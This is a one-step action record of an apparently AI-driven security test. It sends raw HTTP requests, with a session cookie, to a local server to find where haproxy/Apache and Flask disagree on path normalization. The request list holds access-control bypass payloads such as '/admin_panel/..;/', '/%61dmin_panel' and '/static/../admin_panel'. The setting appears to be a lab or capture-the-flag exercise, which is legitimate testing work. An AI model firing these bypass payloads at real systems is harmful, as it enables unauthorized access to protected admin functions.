# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用原始报文测试路径规范化差异, 判定 haproxy/Apache 与 Flask 对路径解析的差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":400,"max-requests":8,"packet":"GET {{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=Yd4lbemEGKIMmhbpVQ-4p-PHD-ujtLa5ui1DDc_WmBw\r\nAccept: */*\r\n\r\n","variables":{"p":["/admin_panel","/admin_panel/..;/","/admin_panel/..;/admin_panel","/./admin_panel","//admin_panel","/admin_panel%20","/%61dmin_panel","/admin_panel/.","/static/../admin_panel"]}},"identifier":"norm_probe_packet"}
```

